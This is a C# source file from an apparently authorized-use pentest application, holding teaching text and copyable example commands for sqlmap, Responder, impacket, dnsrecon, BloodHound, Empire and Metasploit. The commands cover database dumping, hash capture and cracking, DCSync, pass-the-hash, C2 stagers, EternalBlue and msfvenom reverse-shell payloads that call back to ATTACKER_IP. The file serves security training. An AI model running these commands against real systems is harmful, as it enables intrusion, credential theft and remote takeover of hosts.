using System.Collections.Generic;

namespace RangeForge.App.Services;

/// <summary>A copyable example command shown in a guided-tool doc; clicking it loads it into the terminal.</summary>
public sealed record GuidedCommand(string Label, string Command);

/// <summary>A titled block of guidance with optional example commands.</summary>
public sealed record GuidedSection(string Heading, string Body, IReadOnlyList<GuidedCommand> Commands);

/// <summary>
/// One guided Kali tool: teaching content shown on the left of the Kali Toolkit tab. RangeForge does
/// not run these itself — it explains them and loads example commands into a live SSH terminal the
/// operator drives. Authorized/lab use only; every command is scope-checked by the operator.
/// </summary>
public sealed record GuidedTool(string Id, string Name, string Blurb, string InstallCheck,
                                string InstallHint, IReadOnlyList<GuidedSection> Sections);

/// <summary>Content library for the guided Kali tools (sqlmap, Responder, impacket, …).</summary>
public static class GuidedToolDocs
{
    private static GuidedCommand C(string label, string cmd) => new(label, cmd);

    public static readonly List<GuidedTool> All = new()
    {
        new GuidedTool(
            "sqlmap", "sqlmap — SQL injection",
            "Automates finding and exploiting SQL injection. Point it at a URL, a POST body, or a saved " +
            "Burp request; it fingerprints the DBMS, then can enumerate and dump data or get a shell.",
            "command -v sqlmap",
            "Kali: preinstalled. Otherwise: sudo apt install -y sqlmap",
            new List<GuidedSection>
            {
                new("1. Test a parameter",
                    "Give sqlmap an injectable parameter. --batch takes the default answer at every prompt.",
                    new List<GuidedCommand> {
                        C("GET parameter", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch"),
                        C("POST data", "sqlmap -u \"http://TARGET/login\" --data=\"user=a&pass=b\" --batch"),
                        C("From a saved Burp/ZAP request", "sqlmap -r /tmp/request.txt --batch"),
                    }),
                new("2. Enumerate",
                    "Once injectable, walk the database: current user/db, then databases, tables, columns.",
                    new List<GuidedCommand> {
                        C("Banner / current user / db", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --banner --current-user --current-db"),
                        C("List databases", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --dbs"),
                        C("List tables in a db", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch -D DBNAME --tables"),
                        C("Dump a table", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch -D DBNAME -T users --dump"),
                    }),
                new("3. Go deeper",
                    "Raise coverage/aggression, bypass simple WAFs, or drop to an OS/SQL shell. Use higher " +
                    "--level/--risk only in scope — they send many more payloads.",
                    new List<GuidedCommand> {
                        C("More tests", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --level=5 --risk=3"),
                        C("WAF-bypass tamper", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --tamper=space2comment,between"),
                        C("Interactive SQL shell", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --sql-shell"),
                        C("OS shell (if supported)", "sqlmap -u \"http://TARGET/page.php?id=1\" --batch --os-shell"),
                    }),
            }),

        new GuidedTool(
            "responder", "Responder — LLMNR/NBT-NS poisoning",
            "Answers LLMNR/NBT-NS/MDNS name-resolution requests on the local segment to capture NetNTLM " +
            "hashes from Windows hosts. Lab/internal engagements only — it affects every machine on the wire.",
            "command -v responder",
            "Kali: preinstalled. Otherwise: sudo apt install -y responder",
            new List<GuidedSection>
            {
                new("1. Pick your interface",
                    "Find the interface on the target network (e.g. eth0, tun0).",
                    new List<GuidedCommand> { C("List interfaces", "ip -brief addr") }),
                new("2. Analyze first (no poisoning)",
                    "Passive mode watches requests without answering — confirm you're on the right segment " +
                    "before you poison anything.",
                    new List<GuidedCommand> { C("Analyze mode", "sudo responder -I eth0 -A") }),
                new("3. Poison & capture",
                    "-w enables the WPAD rogue proxy, -v is verbose. Leave it running; hashes print live and " +
                    "are written to the logs dir. Stop with the Ctrl-C button.",
                    new List<GuidedCommand> {
                        C("Run responder", "sudo responder -I eth0 -wv"),
                        C("Show captured NetNTLMv2", "cat /usr/share/responder/logs/*NTLMv2* 2>/dev/null"),
                    }),
                new("4. Crack the hashes",
                    "Feed captured NetNTLMv2 to hashcat (mode 5600) — or paste them into RangeForge's Hashcat " +
                    "tool, which can use your GPU selection.",
                    new List<GuidedCommand> {
                        C("hashcat NetNTLMv2", "hashcat -m 5600 /usr/share/responder/logs/hashes.txt /usr/share/wordlists/rockyou.txt"),
                    }),
            }),

        new GuidedTool(
            "impacket", "impacket — AD / Windows toolkit",
            "A suite of Python tools for Windows/Active Directory: credential dumping, Kerberoasting, " +
            "AS-REP roasting, and remote execution. On Kali the binaries are named impacket-<tool>.",
            "command -v impacket-secretsdump || command -v secretsdump.py",
            "Kali: preinstalled (impacket-*). Otherwise: pipx install impacket",
            new List<GuidedSection>
            {
                new("Kerberoasting (GetUserSPNs)",
                    "Request service tickets for SPN accounts and crack them offline (hashcat -m 13100). " +
                    "Needs any valid domain creds.",
                    new List<GuidedCommand> {
                        C("Request TGS", "impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP -request"),
                    }),
                new("AS-REP roasting (GetNPUsers)",
                    "Find accounts with pre-auth disabled and grab their AS-REP (crack with hashcat -m 18200). " +
                    "Works with a userlist and no password.",
                    new List<GuidedCommand> {
                        C("AS-REP roast", "impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip DC_IP -no-pass"),
                    }),
                new("Dump secrets (secretsdump)",
                    "Dump local SAM / domain (DCSync) secrets with admin creds — the practical Mimikatz on Linux.",
                    new List<GuidedCommand> {
                        C("secretsdump over the wire", "impacket-secretsdump DOMAIN/user:password@TARGET_IP"),
                    }),
                new("Remote execution",
                    "Get a shell on a Windows host with admin creds (or a captured hash — pass-the-hash).",
                    new List<GuidedCommand> {
                        C("psexec", "impacket-psexec DOMAIN/user:password@TARGET_IP"),
                        C("wmiexec (quieter)", "impacket-wmiexec DOMAIN/user:password@TARGET_IP"),
                        C("pass-the-hash", "impacket-psexec DOMAIN/user@TARGET_IP -hashes LM:NT"),
                    }),
            }),

        new GuidedTool(
            "dnsrecon", "dnsrecon — DNS enumeration",
            "Active DNS enumeration: standard records, zone-transfer attempts, subdomain brute-force, and " +
            "reverse lookups. Complements RangeForge's passive Domain Intelligence with the noisy/active parts.",
            "command -v dnsrecon",
            "Kali: preinstalled. Otherwise: sudo apt install -y dnsrecon",
            new List<GuidedSection>
            {
                new("1. Standard enumeration",
                    "Pulls SOA, NS, MX, A/AAAA, TXT and SRV records for the domain.",
                    new List<GuidedCommand> {
                        C("Standard records", "dnsrecon -d TARGET.com"),
                        C("Save results (JSON)", "dnsrecon -d TARGET.com -j /tmp/dnsrecon.json"),
                    }),
                new("2. Zone transfer",
                    "Attempts an AXFR against each nameserver — an open transfer dumps the whole zone.",
                    new List<GuidedCommand> { C("Try AXFR", "dnsrecon -d TARGET.com -t axfr") }),
                new("3. Subdomain brute-force",
                    "Guesses hostnames from a wordlist. SecLists' DNS lists are on Kali under /usr/share/seclists.",
                    new List<GuidedCommand> {
                        C("Brute-force subdomains", "dnsrecon -d TARGET.com -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t brt"),
                    }),
                new("4. Reverse lookups",
                    "PTR records across a range — maps IPs back to names.",
                    new List<GuidedCommand> { C("Reverse a CIDR", "dnsrecon -r 10.10.10.0/24") }),
            }),

        new GuidedTool(
            "bloodhound", "BloodHound — AD attack paths",
            "Maps Active Directory attack paths. Collect the data from Kali with bloodhound-python, then " +
            "analyze it in the BloodHound GUI (neo4j-backed). The collection runs here; the graph lives in " +
            "the BloodHound app.",
            "command -v bloodhound-python",
            "Collector: pipx install bloodhound. Analysis GUI: install BloodHound CE + neo4j separately.",
            new List<GuidedSection>
            {
                new("1. Collect with credentials",
                    "Runs against the domain controller with any valid domain creds and writes JSON zips to the " +
                    "current directory. -c all gathers every collection method.",
                    new List<GuidedCommand> {
                        C("Collect (password)", "bloodhound-python -u USER -p 'PASSWORD' -d DOMAIN.local -ns DC_IP -c all"),
                    }),
                new("2. Collect with a hash (pass-the-hash)",
                    "Same collection using an NT hash instead of a password.",
                    new List<GuidedCommand> {
                        C("Collect (hash)", "bloodhound-python -u USER --hashes :NTHASH -d DOMAIN.local -ns DC_IP -c all"),
                    }),
                new("3. Start the analysis backend",
                    "BloodHound stores its graph in neo4j. Start it, then log in once at http://localhost:7474 " +
                    "(default neo4j/neo4j — change it).",
                    new List<GuidedCommand> { C("Start neo4j", "sudo neo4j start") }),
                new("4. Analyze in the GUI",
                    "Launch BloodHound, drag the collected JSON zips onto the window to import, then run a " +
                    "pre-built query like 'Shortest Paths to Domain Admins'. The graphing happens in the GUI, " +
                    "not this terminal.",
                    new List<GuidedCommand> { C("Launch BloodHound", "bloodhound") }),
            }),

        new GuidedTool(
            "empire", "Empire — C2 framework",
            "PowerShell/Python post-exploitation C2. Start the server, connect a client, create a listener and " +
            "a stager, then interact with agents. Empire's client is a menu-driven prompt — commands work here, " +
            "though a full terminal or the Starkiller GUI is smoother. Overlaps RangeForge's Listeners/BeEF.",
            "command -v powershell-empire",
            "Kali: sudo apt install -y powershell-empire (Starkiller GUI optional).",
            new List<GuidedSection>
            {
                new("1. Start the server",
                    "Leave this running. Stop it later with the Ctrl-C button.",
                    new List<GuidedCommand> { C("Start Empire server", "sudo powershell-empire server") }),
                new("2. Connect the client",
                    "From a second connection/shell, open the interactive client. The lines below are typed at " +
                    "Empire's own prompt once the client is running.",
                    new List<GuidedCommand> { C("Start Empire client", "sudo powershell-empire client") }),
                new("3. Create an HTTP listener",
                    "Inside the Empire client prompt.",
                    new List<GuidedCommand> {
                        C("uselistener http", "uselistener http"),
                        C("set Host", "set Host http://ATTACKER_IP:8080"),
                        C("execute", "execute"),
                    }),
                new("4. Generate a stager",
                    "Produce a launcher for the listener, then run it on the target to get an agent.",
                    new List<GuidedCommand> {
                        C("usestager", "usestager multi/launcher"),
                        C("set Listener", "set Listener http"),
                        C("generate", "generate"),
                    }),
                new("5. Work with agents",
                    "List callbacks and interact with one.",
                    new List<GuidedCommand> {
                        C("list agents", "agents"),
                        C("interact", "interact AGENT_NAME"),
                    }),
            }),

        new GuidedTool(
            "metasploit", "Metasploit — exploitation framework",
            "The de-facto exploitation framework: search and run exploit/auxiliary/post modules, set " +
            "options, catch shells, generate payloads with msfvenom, and drive Meterpreter sessions. " +
            "The interactive console runs right in this terminal. Authorized/lab targets only.",
            "command -v msfconsole",
            "Kali: preinstalled. Otherwise: sudo apt install -y metasploit-framework. Optional DB: msfdb init.",
            new List<GuidedSection>
            {
                new("1. Start the console",
                    "-q starts quietly. The optional Postgres DB records hosts/loot and speeds search.",
                    new List<GuidedCommand> {
                        C("Start msfconsole", "msfconsole -q"),
                        C("Init + check the DB (once)", "msfdb init; msfconsole -q -x 'db_status'"),
                    }),
                new("2. Find and select a module",
                    "Search by type/platform/keyword, select with use, then read its options. Modules are " +
                    "exploit/, auxiliary/ (scanners, no shell), and post/ (after access).",
                    new List<GuidedCommand> {
                        C("Search", "search type:exploit platform:windows smb"),
                        C("Use a module", "use exploit/windows/smb/ms17_010_eternalblue"),
                        C("Show info + options", "info"),
                        C("Show options", "show options"),
                    }),
                new("3. Configure and run",
                    "Set the target (RHOSTS), your attack IP (LHOST) and a payload, then check/exploit. " +
                    "Your LHOST is on RangeForge's header when a listener/payload is set.",
                    new List<GuidedCommand> {
                        C("Set target", "set RHOSTS 10.10.10.5"),
                        C("Set your IP", "set LHOST ATTACKER_IP"),
                        C("Set payload", "set payload windows/x64/meterpreter/reverse_tcp"),
                        C("Verify (if supported)", "check"),
                        C("Run", "exploit"),
                    }),
                new("4. Generate a payload (msfvenom)",
                    "Standalone payloads to drop on a target. Run these at the shell (not inside msfconsole).",
                    new List<GuidedCommand> {
                        C("Windows exe", "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe"),
                        C("Linux elf", "msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf"),
                        C("List meterpreter payloads", "msfvenom -l payloads 2>/dev/null | grep meterpreter"),
                    }),
                new("5. Catch shells with a handler",
                    "Start a listener that matches your payload before running it on the target. -j backgrounds it.",
                    new List<GuidedCommand> {
                        C("Use handler", "use exploit/multi/handler"),
                        C("Match payload", "set payload windows/x64/meterpreter/reverse_tcp"),
                        C("Set LHOST/LPORT + run", "set LHOST ATTACKER_IP; set LPORT 4444; run -j"),
                    }),
                new("6. Sessions and Meterpreter",
                    "List and enter sessions; inside Meterpreter, enumerate and pivot. background returns to the console.",
                    new List<GuidedCommand> {
                        C("List sessions", "sessions -l"),
                        C("Interact", "sessions -i 1"),
                        C("Meterpreter: who/where am I", "getuid; sysinfo"),
                        C("Meterpreter: drop to a shell", "shell"),
                    }),
            }),
    };
}
